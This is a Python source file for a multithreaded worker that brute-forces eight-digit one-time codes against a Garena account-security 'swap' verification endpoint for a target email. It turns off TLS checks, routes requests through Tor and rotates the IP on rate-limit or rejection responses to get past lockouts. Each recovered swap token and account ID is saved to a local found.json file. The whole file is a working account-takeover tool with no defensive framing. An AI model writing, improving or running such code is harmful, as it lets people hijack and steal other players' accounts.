import json
import os
import random
import threading
import time
import warnings

import requests

from .tor_ctl import tor_ctl

warnings.filterwarnings('ignore')

FOUND_FILE = 'found.json'
_FOUND_LOCK = threading.Lock()


def record_hit(hit):
    with _FOUND_LOCK:
        data = []
        if os.path.exists(FOUND_FILE):
            try:
                with open(FOUND_FILE) as f:
                    data = json.load(f)
            except Exception:
                data = []

        data.append(hit)

        with open(FOUND_FILE, 'w') as f:
            json.dump(data, f, indent=2)


class SSWorker:
    URL = 'https://100067.connect.garena.com/game/account_security/swap:verify_otp'

    HEADERS = {
        'User-Agent': 'GarenaMSDK/4.0.41',
        'Accept': 'application/json',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Connection': 'close',
    }

    def __init__(self, email, tid, use_tor, stop_event, stats, lock, hits, rate_limit=0.3):
        self.email = email
        self.tid = tid
        self.use_tor = use_tor
        self.stop_event = stop_event
        self.stats = stats
        self.lock = lock
        self.hits = hits
        self.rate_limit = rate_limit

        self._last_req = 0.0
        self._req_lock = threading.Lock()

    def _wait_rate(self):
        with self._req_lock:
            now = time.time()
            gap = now - self._last_req
            if gap < self.rate_limit:
                time.sleep(self.rate_limit - gap)
            self._last_req = time.time()

    def _session(self):
        s = requests.Session()
        if self.use_tor:
            s.proxies = tor_ctl.proxy_dict()
        s.verify = False
        s.timeout = 10
        return s

    def run_once(self):
        if self.stop_event.is_set():
            return

        self._wait_rate()

        otp = random.randint(0, 99999999)
        otp_str = str(otp).zfill(8)

        session = self._session()
        try:
            data = {
                'app_id': '100067',
                'email': self.email,
                'otp': otp_str,
                'locale': 'en_HK',
            }
            r = session.post(self.URL, data=data, headers=self.HEADERS, timeout=10)

            with self.lock:
                self.stats['tried'] += 1

            if r.status_code == 200:
                try:
                    j = r.json()
                    token = j.get('swap_token') or j.get('wap_token') or j.get('token')
                    open_id = j.get('open_id')

                    if token and open_id:
                        hit = {
                            'mode': 'SS',
                            'email': self.email,
                            'otp': otp_str,
                            'token': token,
                            'open_id': open_id,
                            'ts': time.time(),
                        }
                        with self.lock:
                            self.stats['found'] += 1
                            self.hits.append(hit)

                        record_hit(hit)
                        self.stop_event.set()
                        return
                    else:
                        with self.lock:
                            self.stats['fail'] += 1
                except Exception:
                    with self.lock:
                        self.stats['fail'] += 1

            elif r.status_code == 429:
                if self.use_tor:
                    try:
                        tor_ctl.rotate_ip()
                    except Exception:
                        pass
                with self.lock:
                    self.stats['fail'] += 1
                time.sleep(3)

            elif r.status_code in (400, 401, 403):
                if self.use_tor:
                    try:
                        tor_ctl.rotate_ip()
                    except Exception:
                        pass
                with self.lock:
                    self.stats['fail'] += 1
                time.sleep(2)

            else:
                with self.lock:
                    self.stats['fail'] += 1

        except Exception:
            if self.use_tor:
                try:
                    tor_ctl.rotate_ip()
                except Exception:
                    pass
            with self.lock:
                self.stats['fail'] += 1

        finally:
            try:
                session.close()
            except Exception:
                pass
